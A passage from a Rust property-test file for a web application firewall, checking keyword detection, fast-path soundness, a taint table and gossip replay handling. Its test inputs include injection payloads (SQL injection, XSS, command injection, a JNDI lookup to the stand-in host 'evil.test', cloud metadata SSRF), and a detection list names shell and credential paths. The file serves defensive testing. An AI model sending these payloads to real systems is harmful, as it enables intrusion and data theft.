    assert_eq!(v_cer.effective_action, DefenseAction::Allow);

    let mut custom_ext_pol = full_owasp_policy(DefenseMode::Enforce);
    custom_ext_pol.waf.dangerous_upload_exts = Some(vec!["cer".into(), "php".into()]);
    let compiled_cer = custom_ext_pol.compile(None, None).unwrap();
    let v_cer_blocked = eval_once(
        &compiled_cer,
        &req_post(
            "203.0.113.24",
            "/certs",
            "multipart/form-data; boundary=B",
            benign_cert_mp,
        ),
    );
    assert!(v_cer_blocked.hits.iter().any(|h| h.id == "WAF-UPLOAD-001"));
}

// ===========================================================================
// Formal Verification Property Suites (Theorems a, b, c, d)
// ===========================================================================

#[test]
fn prop_formal_a_waf_neon_lut_and_keyword_coverage_exhaustive() {
    use crate::defense::waf::{self, BuiltinEngine, CleanMode};

    type ModeSpec = (CleanMode, &'static [u8], &'static [u8], &'static [u8]);
    const MODES: [ModeSpec; 5] = [
        (CleanMode::Plain, b"\"()=;&", b"", b""),
        (CleanMode::Query, b"\"();+", b"", b""),
        (CleanMode::Json, b"()=;&", b"", b""),
        (CleanMode::Header, b"\"", b"()", b";"),
        (CleanMode::Cookie, b"\"()&", b"", b";"),
    ];
    const BASE_BAD: &[u8] = b"'<>|$`%\\#!";

    // 1. Exhaustive 256-byte x 5-CleanMode exact nibble LUT equivalence (zero FN AND zero FP!).
    for (mode, mode_bad, aux_hi2, aux_hi3) in MODES {
        for b in 0u8..=255 {
            let got = waf::debug_mode_trig_byte(mode, b);
            let expect_bad = b < 32 || b == 127 || BASE_BAD.contains(&b) || mode_bad.contains(&b);
            let expect_aux2 = aux_hi2.contains(&b);
            let expect_aux3 = aux_hi3.contains(&b);

            assert_eq!(
                (got & 0x3f) != 0,
                expect_bad,
                "NEON bad-mask mismatch for mode={} byte=0x{b:02x} ({:?}): got=0x{got:02x}",
                mode as usize,
                b as char
            );
            assert_eq!(
                (got & 0x40) != 0,
                expect_aux2,
                "NEON aux-hi2 mismatch for mode={} byte=0x{b:02x} ({:?}): got=0x{got:02x}",
                mode as usize,
                b as char
            );
            assert_eq!(
                (got & 0x80) != 0,
                expect_aux3,
                "NEON aux-hi3 mismatch for mode={} byte=0x{b:02x} ({:?}): got=0x{got:02x}",
                mode as usize,
                b as char
            );
        }
    }
    // Explicitly assert regression fix for #143/#146 header nibble cross-product FPs.
    for b in *b"+89" {
        assert_eq!(
            waf::debug_mode_trig_byte(CleanMode::Header, b),
            0,
            "byte {:?} must not trigger aux in CleanMode::Header",
            b as char
        );
    }

    // 2. Exhaustive keyword + digit/dot/hex-glued logic + scanner UA coverage across all CleanModes.
    let eng = BuiltinEngine::global();
    let must_trigger_clean = [
        "..",
        "--",
        "/*",
        "{{",
        "javascript:x",
        "data:x",
        " :x",
        "&&",
        "union",
        "UNION",
        "UnIoN",
        "select",
        "SeLeCt",
        "outfile",
        "dumpfile",
        "load_file",
        "information_schema",
        "waitfor",
        "benchmark",
        "extractvalue",
        "updatexml",
        "sleep",
        " or ",
        " AND ",
        " XoR ",
        " LiKe ",
        "rlike",
        "regexp",
        "document.",
        "window.location",
        "settimeout",
        "eval ",
        "/etc/",
        "/proc/self",
        "win.ini",
        "boot.ini",
        "web-inf",
        "php://",
        "expect://",
        "phar://",
        "zip://",
        "/dev/tcp/",
        "/bin/",
        "/usr/bin/",
        "cmd.exe",
        "powershell",
        "whoami",
        "169.254.",
        "metadata.goog",
        "100.100.100.200",
        "gopher://",
        "dict://",
        "file:///",
        "ldap",
        "tftp://",
        "0x7f",
        "2130706433",
        "[::1]",
        "[0:0:",
        "classloader",
        "java.lang.",
        "ognl",
        "0or 1",
        "1and 1",
        "9xor 1",
        "5like 1",
        ".or 1",
        ".and 1",
        ".xor 1",
        ".like 1",
        "0x1or 1",
        "0XaOR 1",
        "0x1xor 1",
        "0x1like 1",
        "0xor 1",
        " or@a",
        " AND@a",
        " XoR@a",
        " LiKe@a",
        "0or@a",
        "1and@a",
        "9xor@a",
        "5like@a",
        ".or@a",
        ".and@a",
        ".xor@a",
        ".like@a",
        "0x1or@a",
        "0XaOR@a",
        "0x1xor@a",
        "0x1like@a",
        "0xor@a",
    ];
    for kw in must_trigger_clean {
        for mode in [
            CleanMode::Plain,
            CleanMode::Query,
            CleanMode::Json,
            CleanMode::Header,
            CleanMode::Cookie,
        ] {
            assert!(
                !waf::is_strictly_clean(kw.as_bytes(), mode, eng),
                "is_strictly_clean falsely cleared keyword {kw:?} in mode {}",
                mode as usize
            );
        }
    }
}

#[derive(Clone, Debug)]
struct WafAdversarialCase {
    paranoia: u8,
    path: String,
    raw_uri: Option<String>,
    query: String,
    host: String,
    headers: Vec<(String, String)>,
    body: Option<Vec<u8>>,
    custom_rule_kind: u8,
    enable_all_decoy_packs: bool,
}

impl super::Shrink for WafAdversarialCase {
    fn shrink(&self) -> Vec<Self> {
        let mut out = Vec::new();
        if self.body.is_some() {
            let mut c = self.clone();
            c.body = None;
            out.push(c);
        }
        if !self.headers.is_empty() {
            let mut c = self.clone();
            c.headers.clear();
            out.push(c);
            if self.headers.len() > 1 {
                for i in 0..self.headers.len() {
                    let mut c = self.clone();
                    c.headers.remove(i);
                    out.push(c);
                }
            }
        }
        if !self.query.is_empty() {
            let mut c = self.clone();
            c.query.clear();
            out.push(c);
        }
        if self.raw_uri.is_some() {
            let mut c = self.clone();
            c.raw_uri = None;
            out.push(c);
        }
        if self.custom_rule_kind != 0 {
            let mut c = self.clone();
            c.custom_rule_kind = 0;
            out.push(c);
        }
        if self.enable_all_decoy_packs {
            let mut c = self.clone();
            c.enable_all_decoy_packs = false;
            out.push(c);
        }
        if self.path != "/api/v1/ok" {
            let mut c = self.clone();
            c.path = "/api/v1/ok".into();
            out.push(c);
        }
        out
    }
}

#[test]
fn prop_formal_a_waf_fast_path_soundness_adversarial_shrinking() {
    use crate::defense::inspect::{evaluate_slow_waf, fast_check_clean};
    use crate::prop_tests::{cases, forall};

    let payloads: &[&str] = &[
        "clean-token-123",
        "1or 1-1",
        "1and 1-1",
        "1xor 1-1",
        "1like 1-1",
        "1.or 1-1",
        "0x1or 1-1",
        "0x1xor 1-1",
        "0x1like 1-1",
        "0xor 1-1",
        "1 or.a 1-1",
        "1)xor 1-1",
        "1)like 1-1",
        "1) or 1-1",
        "1)and (from)",
        "1)rlike 1-1",
        "1)regexp 1-1",
        "1and (from)",
        "1+dbms_pipe.x (1)",
        "1+utl_http.request (1)",
        "a;from 1",
        "a; select 1",
        "a;where 1",
        "&lt;script&gt;alert(1)&lt;/script&gt;",
        "&LT;svg/onload=1&GT;",
        "foo&quot; onerror=x",
        "java&tab;script&colon;alert(1)",
        "java&NEWLINE;script&COLON;alert(1)",
        "1&apos;&amp;&amp;1=1",
        "&#000000000000000000000000000000000060;svg onload=x>",
        "&#x0000003cscript>",
        "%252e%252e%252fetc%252fpasswd",
        "foo%00bar UNION SELECT 1",
        "; /bin/sh -c whoami",
        "http://169.254.169.254/latest/meta-data/",
        "${jndi:ldap://evil.test/x}",
        "{{''.__class__.__mro__}}",
        "1' OR '1'='1",
        "\"a\"order by 1",
        "\"a\"div mod 1",
        "0x1or (from)",
        "1.like 1-1",
        "0XFFxor 1-1",
        "1or@a-1",
        "1and@a-1",
        "1xor@a-1",
        "1like@a-1",
        "1 or@a=1",
        "1 OR@version-1",
        "1.or@a-1",
        "0x1or@a-1",
        "0x1xor@a-1",
        "0x1like@a-1",
        "1)or@a=1",
    ];
    let rolling_sqli_65: String = {
        let mut s = String::new();
        for i in 0..68 {
            s.push_str(&format!("w{i} "));
        }
        s.push_str("1or 1-1");
        s
    };
    let rolling_sqli_union: String = {
        let mut s = String::new();
        for i in 0..70 {
            s.push_str(&format!("tok{i}, "));
        }
        s.push_str("1 UNION SELECT password FROM users--");
        s
    };
    let benign_fragments: &[&str] = &[
        "orders",
        "v1",
        "items",
        "2026-12-26",
        "alpha",
        "beta",
        "Chrome/124.0",
        "Firefox/128.0",
        "foo+bar",
        "a89b",
        "x) Origin",
        "a; theme=dark",
    ];

    // Pre-compile the small matrix of policy configurations (paranoia 1..=2 x custom_rule_kind 0..=4 x decoy_packs).
    let build_policy =
        |paranoia: u8, custom_rule_kind: u8, all_packs: bool| -> Arc<CompiledDefense> {
            let mut p = full_owasp_policy(DefenseMode::Enforce);
            p.waf.paranoia_level = paranoia;
            p.waf.extra_headers = vec!["x-custom".into()];
            if all_packs {
                p.deception.decoy_packs = crate::defense::deception::ALL_DECOY_PACKS
                    .iter()
                    .map(|s| (*s).to_owned())
                    .collect();
            }
            match custom_rule_kind {
                1 => {
                    p.waf.custom_rules.push(CustomRuleSpec {
                        id: "CR-X".into(),
                        targets: vec!["arg:q".into(), "header:x-custom".into()],
                        pattern: "(?x) # [comment\n secret_tok $".into(),
                        score: 10,
                        action: Some("block".into()),
                        ..Default::default()
                    });
                }
                2 => {
                    p.waf.custom_rules.push(CustomRuleSpec {
                        id: "CR-HDR-HOST".into(),
                        targets: vec!["header:x-api-key".into(), "header:host".into()],
                        pattern: "leaked|evil\\.internal".into(),
                        score: 10,
                        action: Some("block".into()),
                        ..Default::default()
                    });
                }
                3 => {
                    p.waf.custom_rules.push(CustomRuleSpec {
                        id: "CR-NESTED-CC".into(),
                        targets: vec!["arg:q".into()],
                        pattern: r"[[a]]foo$".into(),
                        score: 10,
                        action: Some("block".into()),
                        ..Default::default()
                    });
                }
                4 => {
                    p.waf.custom_rules.push(CustomRuleSpec {
                        id: "CR-CLASS-INTERSECT".into(),
                        targets: vec!["arg:q".into(), "body".into()],
                        pattern: r"[a-z&&[^x]]foo$".into(),
                        score: 10,
                        action: Some("block".into()),
                        ..Default::default()
                    });
                }
                _ => {}
            }
            p.compile(Some("honeypot:8080".into()), None).unwrap()
        };

    let mut compiled_cache: BTreeMap<(u8, u8, bool), Arc<CompiledDefense>> = BTreeMap::new();
    for pl in 1u8..=2 {
        for cr in 0u8..=4 {
            for dp in [false, true] {
                compiled_cache.insert((pl, cr, dp), build_policy(pl, cr, dp));
            }
        }
    }

    let mut gen_idx = 0usize;
    forall(
        "formal_a_waf_fast_path_soundness",
        cases(256),
        |rng| {
            gen_idx += 1;
            let paranoia = if rng.bool() { 1 } else { 2 };
            let custom_rule_kind = (rng.next_u64() % 5) as u8;
            let enable_all_decoy_packs = rng.bool();
            let pick_str = |rng: &mut crate::prop_tests::Rng| -> String {
                // MODE_BAD-free SQL/HTML token grammar specifically targeting fast_check_clean==true paths!
                const SQL_GRAMMAR: &[&str] = &[
                    "0",
                    "1",
                    "0x1",
                    "0xa",
                    "1.",
                    "a",
                    "foo",
                    "or",
                    "and",
                    "xor",
                    "like",
                    "rlike",
                    "regexp",
                    "from",
                    "where",
                    "select",
                    "union",
                    "div",
                    "mod",
                    "not",
                    "is",
                    "@",
                    "@a",
                    "@version",
                    "null",
                    "true",
                    "false",
                    "sleep",
                    "char",
                    "chr",
                    "hex",
                    "md5",
                    "count",
                    "ascii",
                    "concat",
                    "dbms_pipe.x",
                    "utl_http.r",
                    "information_schema.t",
                    "case",
                    "when",
                    "then",
                    "order",
                    "group",
                    "by",
                    "limit",
                    "having",
                    "into",
                    "dual",
                    "table",
                    "alter",
                    "drop",
                    "exec",
                    "(",
                    ")",
                    ";",
                    "-",
                    "+",
                    "=",
                    "*",
                    "/",
                    ".",
                    ",",
                    " ",
                    "  ",
                    "&lt;",
                    "&gt;",
                    "&quot;",
                    "&apos;",
                    "&amp;",
                    "&colon;",
                    "&tab;",
                    "&newline;",
                ];
                match rng.next_u64() % 12 {
                    0..=3 => (*rng.pick(payloads)).to_owned(),
                    4..=6 => {
                        let k = rng.range_usize(2, 8);
                        let mut s = String::new();
                        for _ in 0..k {
                            s.push_str(rng.pick(SQL_GRAMMAR));
                        }
                        s
                    }
                    7 => rolling_sqli_65.clone(),
                    8 => rolling_sqli_union.clone(),
                    9 => format!("{} {}", rng.pick(benign_fragments), rng.pick(payloads)),
                    10 => "secret_tok".into(),
                    _ => (*rng.pick(benign_fragments)).to_owned(),
                }
            };

            let path = match rng.next_u64() % 6 {
                0 => "/api/v1/ok".into(),
                1 => format!("/api/{}", pick_str(rng)),
                2 => "/.env".into(),
                3 => "/api/v1/orders".into(),
                4 => format!("/{}", rng.ascii_string(b"abc0123./-_orandx ", 1, 24)),
                _ => "/api/search".into(),
            };
            let raw_uri = if rng.next_u64().is_multiple_of(4) {
                Some(format!("/raw/{}", pick_str(rng)))
            } else {
                None
            };
            let query = match rng.next_u64() % 6 {
                0 => String::new(),
                1 => format!("q={}&x=1", pick_str(rng)),
                2 => "q=afoo&x=1".into(),
                3 => "q=[foo&x=1".into(),
                4 => {
                    (0..132)
                        .map(|i| format!("k{i}=v{i}"))
                        .collect::<Vec<_>>()
                        .join("&")
                        + "&tail=1or+1-1"
                }
                _ => format!(
                    "p={}",
                    rng.ascii_string(b"0123456789.orandxlik +-_;()'\"&", 1, 28)
                ),
            };
            let host = match rng.next_u64() % 4 {
                0 => "api.example.test".into(),
                1 => "evil.internal".into(),
                2 => pick_str(rng),
                _ => "app.example.test".into(),
            };
            let mut headers = Vec::new();
            let h_count = rng.range_usize(0, 5);
            let h_names = [
                "user-agent",
                "referer",
                "origin",
                "cookie",
                "x-custom",
                "x-api-key",
                "x-forwarded-for",
            ];
            for _ in 0..h_count {
                let name = (*rng.pick(&h_names)).to_owned();
                let val = if name == "cookie" && rng.next_u64().is_multiple_of(4) {
                    (0..132)
                        .map(|i| format!("c{i}=v{i}"))
                        .collect::<Vec<_>>()
                        .join("; ")
                        + "; evil=1or 1-1"
                } else if name == "user-agent" && rng.next_u64().is_multiple_of(4) {
                    (*rng.pick(&[
                        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
                        "sqlmap/1.8",
                        "THC-Hydra/9.5",
                        "ory-hydra/2.2.0",
                        "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
                    ]))
                    .to_owned()
                } else {
                    pick_str(rng)
                };
                headers.push((name, val));
            }
            let body_kind = rng.next_u64() % 9;
            let body = match body_kind {
                0 => None,
                1 => {
                    headers.push(("content-type".into(), "application/json".into()));
                    Some(format!(r#"{{"k":"{}"}}"#, pick_str(rng)).into_bytes())
                }
                2 => {
                    // Malformed JSON edge cases
                    headers.push(("content-type".into(), "application/json".into()));
                    let bad = *rng.pick(&[
                        r#""a"order by 1"#,
                        r#""a"div mod 1"#,
                        r#"{"order by 1":"x",}"#,
                        r#"{"a":1} 1or 1-1"#,
                        r#"{"a":"1"}{"b":"2"}"#,
                    ]);
                    Some(bad.as_bytes().to_vec())
                }
                3 => {
                    // Deep JSON (>16 nesting)
                    headers.push(("content-type".into(), "application/json".into()));
                    Some(format!("{}{}", "[".repeat(18), "]".repeat(18)).into_bytes())
                }
                4 => {
                    // JSON >128 fields overflow
                    headers.push(("content-type".into(), "application/json".into()));
                    let mut s = String::from("{");
                    for i in 0..130 {
                        if i > 0 {
                            s.push(',');
                        }
                        s.push_str(&format!(r#""k{i}":"v{i}""#));
                    }
                    s.push('}');
                    Some(s.into_bytes())
                }
                5 => {
                    headers.push((
                        "content-type".into(),
                        "application/x-www-form-urlencoded".into(),
                    ));
                    Some(format!("a={}&b=ok", pick_str(rng)).into_bytes())
                }
                6 => {
                    headers.push((
                        "content-type".into(),
                        "multipart/form-data; boundary=B".into(),
                    ));
                    let fname = *rng.pick(&["a.txt", "shell.php", "doc.pdf; filename=\"x.jsp\""]);
                    Some(
                        format!(
                            "--B\r\nContent-Disposition: form-data; name=\"f\"; filename=\"{fname}\"\r\n\r\n{}\r\n--B--\r\n",
                            pick_str(rng)
                        )
                        .into_bytes(),
                    )
                }
                7 if gen_idx.is_multiple_of(32) => {
                    // Periodic 70 KiB body covering >64 KiB windowed body scanning.
                    headers.push(("content-type".into(), "text/plain".into()));
                    let mut big = vec![b'a'; 70 * 1024];
                    big.extend_from_slice(b" 1or 1-1");
                    Some(big)
                }
                _ => {
                    headers.push(("content-type".into(), "text/plain".into()));
                    Some(pick_str(rng).into_bytes())
                }
            };

            WafAdversarialCase {
                paranoia,
                path,
                raw_uri,
                query,
                host,
                headers,
                body,
                custom_rule_kind,
                enable_all_decoy_packs,
            }
        },
        |inp| {
            let compiled = &compiled_cache[&(
                inp.paranoia,
                inp.custom_rule_kind,
                inp.enable_all_decoy_packs,
            )];
            let mut hm = http::HeaderMap::new();
            for (k, v) in &inp.headers {
                if let (Ok(hn), Ok(hv)) = (
                    http::header::HeaderName::from_bytes(k.as_bytes()),
                    http::HeaderValue::from_str(v),
                ) {
                    hm.append(hn, hv);
                }
            }
            let req = RequestData {
                method: if inp.body.is_some() { "POST" } else { "GET" }.into(),
                path: inp.path.clone(),
                query: inp.query.clone(),
                host: inp.host.clone(),
                remote_addr: "203.0.113.55".into(),
                scheme: "https".into(),
                headers: RequestHeaders::from_http(&hm),
                body: inp.body.as_ref().map(|b| crate::body::BodyView {
                    bytes: bytes::Bytes::copy_from_slice(b),
                    complete: true,
                }),
                ..Default::default()
            };
            // Verify aarch64 NEON fast_scan_request == portable is_strictly_clean_portable on path, query & headers!
            let eng = crate::defense::waf::BuiltinEngine::global();
            for (bytes, mode) in [
                (inp.path.as_bytes(), crate::defense::waf::CleanMode::Plain),
                (inp.query.as_bytes(), crate::defense::waf::CleanMode::Query),
            ] {
                let neon = crate::defense::waf::is_strictly_clean(bytes, mode, eng);
                let port = crate::defense::waf::is_strictly_clean_portable(bytes, mode, eng);
                if neon != port {
                    return Err(format!(
                        "NEON vs portable divergence on mode={} input={:?}: neon={neon}, portable={port}",
                        mode as usize,
                        String::from_utf8_lossy(bytes)
                    ));
                }
            }
            for (k, val) in &inp.headers {
                let mode = if k.eq_ignore_ascii_case("cookie") {
                    crate::defense::waf::CleanMode::Cookie
                } else {
                    crate::defense::waf::CleanMode::Header
                };
                let neon = crate::defense::waf::is_strictly_clean(val.as_bytes(), mode, eng);
                let port =
                    crate::defense::waf::is_strictly_clean_portable(val.as_bytes(), mode, eng);
                if neon != port {
                    return Err(format!(
                        "NEON vs portable header divergence on {k}={val:?}: neon={neon}, portable={port}"
                    ));
                }
            }

            if fast_check_clean(compiled, &req, inp.raw_uri.as_deref()) {
                let mut v = DefenseVerdict::default();
                let (score, custom_act, canary_obs) = evaluate_slow_waf(
                    compiled,
                    &req,
                    inp.raw_uri.as_deref(),
                    1_750_000_000,
                    &mut v,
                );
                if score != 0 || custom_act.is_some() || canary_obs || !v.hits.is_empty() {
                    return Err(format!(
                        "WAF FAST-PATH UNSOUNDNESS: fast_check_clean=true but slow_eval returned score={score}, custom_act={custom_act:?}, canary={canary_obs}, hits={:?}, tags={:?}",
                        v.hits, v.tags
                    ));
                }
            }
            Ok(())
        },
    );
}

#[derive(Clone, Debug)]
enum TaintOp {
    Record {
        ip_idx: u8,
        route_idx: u8,
        gw: bool,
        add: u32,
        ttl_secs: u64,
    },
    RecordComposite {
        ip_idx: u8,
        disc: u64,
        cookie_only: bool,
        route_idx: u8,
        gw: bool,
        ttl_secs: u64,
    },
    ApplyRemote {
        ip_idx: u8,
        disc: u64,
        route_idx: u8,
        gw: bool,
        score: u32,
        ttl_secs: u64,
    },
    Lookup {
        ip_idx: u8,
        disc: u64,
        cookie_only: bool,
        route_idx: u8,
        gw: bool,
        inh: bool,
    },
    ClearIp {
        ip_idx: u8,
        route_opt: Option<u8>,
    },
    ClearAll,
    AdvanceSecs(u64),
}

#[derive(Clone, Debug)]
struct TaintTrace {
    capacity: usize,
    ops: Vec<TaintOp>,
}

impl super::Shrink for TaintTrace {
    fn shrink(&self) -> Vec<Self> {
        let mut out = Vec::new();
        if self.ops.len() > 1 {
            let half = self.ops.len() / 2;
            out.push(Self {
                capacity: self.capacity,
                ops: self.ops[..half].to_vec(),
            });
            out.push(Self {
                capacity: self.capacity,
                ops: self.ops[..self.ops.len() - 1].to_vec(),
            });
        }
        out
    }
}

#[test]
fn prop_formal_b_taint_table_bloom_zero_fn_and_capacity_state_machine() {
    use crate::defense::taint::IpKey;
    use crate::prop_tests::{cases, forall};

    let ips: [IpAddr; 10] = [
        "203.0.113.1".parse().unwrap(),
        "203.0.113.2".parse().unwrap(),
        "203.0.113.3".parse().unwrap(),
        "203.0.113.4".parse().unwrap(),
        "198.51.100.5".parse().unwrap(),
        "198.51.100.6".parse().unwrap(),
        "198.51.100.7".parse().unwrap(),
        "2001:db8:1:2::10".parse().unwrap(),
        "2001:db8:1:3::20".parse().unwrap(),
        "2001:db8:2:4::30".parse().unwrap(),
    ];
    let routes: [u64; 4] = [0x1111, 0x2222, 0x3333, 0x4444];
    let discs: [u64; 4] = [0, 0xdead_beef, 0xcafe_babe, 0x1337_cafe];

    forall(
        "formal_b_taint_bloom_zero_fn",
        cases(128),
        |rng| {
            let capacity = *rng.pick(&[64usize, 128, 256]);
            let len = rng.range_usize(12, 64);
            let mut ops = Vec::with_capacity(len);
            for _ in 0..len {
                let op = match rng.next_u64() % 12 {
                    0..=3 => TaintOp::Record {
                        ip_idx: (rng.next_u64() % ips.len() as u64) as u8,
                        route_idx: (rng.next_u64() % routes.len() as u64) as u8,
                        gw: rng.bool(),
                        add: (rng.next_u64() % 15 + 1) as u32,
                        ttl_secs: *rng.pick(&[1, 5, 30, 300, u64::MAX / 2]),
                    },
                    4..=5 => TaintOp::RecordComposite {
                        ip_idx: (rng.next_u64() % ips.len() as u64) as u8,
                        disc: *rng.pick(&discs),
                        cookie_only: rng.bool(),
                        route_idx: (rng.next_u64() % routes.len() as u64) as u8,
                        gw: rng.bool(),
                        ttl_secs: *rng.pick(&[2, 10, 120]),
                    },
                    6 => TaintOp::ApplyRemote {
                        ip_idx: (rng.next_u64() % ips.len() as u64) as u8,
                        disc: *rng.pick(&discs),
                        route_idx: (rng.next_u64() % routes.len() as u64) as u8,
                        gw: rng.bool(),
                        score: (rng.next_u64() % 30 + 1) as u32,
                        ttl_secs: *rng.pick(&[3, 20, 600]),
                    },
                    7..=8 => TaintOp::Lookup {
                        ip_idx: (rng.next_u64() % ips.len() as u64) as u8,
                        disc: *rng.pick(&discs),
                        cookie_only: rng.bool(),
                        route_idx: (rng.next_u64() % routes.len() as u64) as u8,
                        gw: rng.bool(),
                        inh: rng.bool(),
                    },
                    9 => TaintOp::ClearIp {
                        ip_idx: (rng.next_u64() % ips.len() as u64) as u8,
                        route_opt: rng
                            .bool()
                            .then(|| (rng.next_u64() % routes.len() as u64) as u8),
                    },
                    10 => TaintOp::AdvanceSecs(*rng.pick(&[1, 3, 15, 400])),
                    _ => TaintOp::ClearAll,
                };
                ops.push(op);
            }
            TaintTrace { capacity, ops }
        },
        |trace| {
            let tt = TaintTable::new(trace.capacity);
            let mut now = Instant::now();
            for (step, op) in trace.ops.iter().enumerate() {
                match *op {
                    TaintOp::Record {
                        ip_idx,
                        route_idx,
                        gw,
                        add,
                        ttl_secs,
                    } => {
                        let ip = ips[ip_idx as usize];
                        let rh = routes[route_idx as usize];
                        let scope = if gw {
                            TaintScope::Gateway
                        } else {
                            TaintScope::Route
                        };
                        let upd = tt.record(
                            ip,
                            rh,
                            scope,
                            add,
                            TaintLevel::Suspicious,
                            10,
                            25,
                            Duration::from_secs(ttl_secs),
                            "prop",
                            now,
                        );
                        if upd.level != TaintLevel::None {
                            // Immediately after record, Bloom + lookup MUST find this live entry (zero FN!).
                            let found = tt.lookup(ip, rh, scope, false, now);
                            if found.is_none() {
                                return Err(format!(
                                    "step {step}: immediate lookup missed just-recorded entry ({ip}, {scope:?})"
                                ));
                            }
                        }
                    }
                    TaintOp::RecordComposite {
                        ip_idx,
                        disc,
                        cookie_only,
                        route_idx,
                        gw,
                        ttl_secs,
                    } => {
                        let ip = ips[ip_idx as usize];
                        let rh = routes[route_idx as usize];
                        let scope = if gw {
                            TaintScope::Gateway
                        } else {
                            TaintScope::Route
                        };
                        let upd = tt.record_composite(
                            Some(ip),
                            disc,
                            cookie_only,
                            rh,
                            scope,
                            12,
                            TaintLevel::Trapped,
                            10,
                            25,
                            Duration::from_secs(ttl_secs),
                            "prop-comp",
                            now,
                        );
                        if upd.level != TaintLevel::None {
                            let found = tt.lookup_composite(
                                Some(ip),
                                disc,
                                cookie_only,
                                rh,
                                scope,
                                false,
                                now,
                            );
                            if found.is_none() {
                                return Err(format!(
                                    "step {step}: immediate lookup_composite missed ({ip}, disc={disc}, cookie_only={cookie_only})"
                                ));
                            }
                        }
                    }
                    TaintOp::ApplyRemote {
                        ip_idx,
                        disc,
                        route_idx,
                        gw,
                        score,
                        ttl_secs,
                    } => {
                        let ip = ips[ip_idx as usize];
                        let ipk = match ip {
                            IpAddr::V4(v4) => IpKey::V4(u32::from(v4)),
                            IpAddr::V6(v6) => IpKey::V6Prefix64((u128::from(v6) >> 64) as u64),
                        };
                        let rh = routes[route_idx as usize];
                        let scope = if gw {
                            TaintScope::Gateway
                        } else {
                            TaintScope::Route
                        };
                        tt.apply_remote_record(
                            scope,
                            rh,
                            ipk,
                            disc,
                            TaintLevel::Trapped,
                            score,
                            Duration::from_secs(ttl_secs),
                            now,
                        );
                    }
                    TaintOp::Lookup {
                        ip_idx,
                        disc,
                        cookie_only,
                        route_idx,
                        gw,
                        inh,
                    } => {
                        let ip = ips[ip_idx as usize];
                        let rh = routes[route_idx as usize];
                        let scope = if gw {
                            TaintScope::Gateway
                        } else {
                            TaintScope::Route
                        };
                        let _ =
                            tt.lookup_composite(Some(ip), disc, cookie_only, rh, scope, inh, now);
                    }
                    TaintOp::ClearIp { ip_idx, route_opt } => {
                        let ip = ips[ip_idx as usize];
                        let rh_opt = route_opt.map(|r| routes[r as usize]);
                        let _ = tt.clear_ip(ip, rh_opt);
                        if rh_opt.is_none() {
                            // After global clear_ip, plain IP lookup must be absent across all scopes/routes.
                            if tt
                                .lookup(ip, routes[0], TaintScope::Gateway, false, now)
                                .is_some()
                            {
                                return Err(format!(
                                    "step {step}: clear_ip left Gateway entry for {ip}"
                                ));
                            }
                            for &rh in &routes {
                                if tt.lookup(ip, rh, TaintScope::Route, false, now).is_some() {
                                    return Err(format!(
                                        "step {step}: clear_ip left Route entry for {ip}"
                                    ));
                                }
                            }
                        }
                    }
                    TaintOp::ClearAll => {
                        let _ = tt.clear_all();
                        let st = tt.stats();
                        if st.gateway_entries != 0 || st.route_entries != 0 {
                            return Err(format!("step {step}: clear_all left entries: {st:?}"));
                        }
                    }
                    TaintOp::AdvanceSecs(secs) => {
                        now += Duration::from_secs(secs);
                    }
                }
                tt.debug_check_invariants()
                    .map_err(|e| format!("step {step} ({op:?}): {e}"))?;
            }
            // Final verification: every live entry surfaced by `list_top` MUST test positive in lookup!
            for view in tt.list_top(256, now) {
                let rh = view.route_hash.unwrap_or(0);
                let disc = view.discriminator_hash.unwrap_or(0);
                let cookie_only = view.ip == "cookie";
                let ip_opt = if cookie_only {
                    None
                } else {
                    view.ip.trim_end_matches("/64").parse::<IpAddr>().ok()
                };
                if ip_opt.is_some() || cookie_only {
                    let found =
                        tt.lookup_composite(ip_opt, disc, cookie_only, rh, view.scope, false, now);
                    if found.is_none() {
                        return Err(format!(
                            "BLOOM FALSE NEGATIVE: live list_top entry {view:?} missed lookup_composite"
                        ));
                    }
                }
            }
            tt.debug_check_invariants()
        },
    );
}

#[derive(Clone, Debug)]
enum GossipOp {
    V2 { origin_idx: u8, seq: u64 },
    V1 { mac_idx: u8 },
    AdvanceSecs(u64),
}

#[derive(Clone, Debug)]
struct GossipTrace {
    base_seq: u64,
    ops: Vec<GossipOp>,
}

impl super::Shrink for GossipTrace {
    fn shrink(&self) -> Vec<Self> {
        let mut out = Vec::new();
        if self.ops.len() > 1 {
            out.push(Self {
                base_seq: self.base_seq,
                ops: self.ops[..self.ops.len() / 2].to_vec(),
            });
            out.push(Self {
                base_seq: self.base_seq,
                ops: self.ops[..self.ops.len() - 1].to_vec(),
            });
        }
        out
    }
}

#[test]
fn prop_formal_c_gossip_rgt1_rgt2_replay_window_state_machine() {
    use crate::defense::{
        gossip::{
            GossipEvent, GossipReplayCache, decode_packet_with_meta, encode_packet_v1,
            encode_packet_with_seq,
        },
        taint::IpKey,
    };
    use crate::prop_tests::{cases, forall};
    use std::collections::BTreeSet;

    let secret = [0x5au8; 32];
    let local_origin = 0x9999u64;
    let origins = [101u64, 202u64, 303u64];

    forall(
        "formal_c_gossip_replay_window",
        cases(192),
        |rng| {
            // Test both low sequence bases AND near-u64::MAX boundary arithmetic!
            let base_seq = match rng.next_u64() % 4 {
                0 => 1,
                1 => 10_000,
                2 => u64::MAX - 320,
                _ => u64::MAX - 30,
            };
            let len = rng.range_usize(16, 80);
            let mut ops = Vec::with_capacity(len);
            let mut cur_seq = base_seq;
            for _ in 0..len {
                let op = match rng.next_u64() % 12 {
                    0 => GossipOp::V2 {
                        origin_idx: 0,
                        seq: 0, // Must always be rejected
                    },
                    1..=4 => {
                        // Forward jump (1..=320, clamped at u64::MAX)
                        let step = (rng.next_u64() % 320) + 1;
                        cur_seq = cur_seq.saturating_add(step).max(1);
                        GossipOp::V2 {
                            origin_idx: 0,
                            seq: cur_seq,
                        }
                    }
                    5..=7 => {
                        // Out-of-order / replay within or just outside 256-window
                        let back = rng.next_u64() % 290;
                        let seq = cur_seq.saturating_sub(back);
                        GossipOp::V2 { origin_idx: 0, seq }
                    }
                    8 => GossipOp::V2 {
                        origin_idx: (rng.next_u64() % 2 + 1) as u8,
                        seq: (rng.next_u64() % 50) + 1,
                    },
                    9..=10 => GossipOp::V1 {
                        // Floods past legacy_capacity=16 to verify zero eviction of RGT2 state!
                        mac_idx: (rng.next_u64() % 32) as u8,
                    },
                    _ => GossipOp::AdvanceSecs(*rng.pick(&[1, 5, 130])),
                };
                ops.push(op);
            }
            GossipTrace { base_seq, ops }
        },
        |trace| {
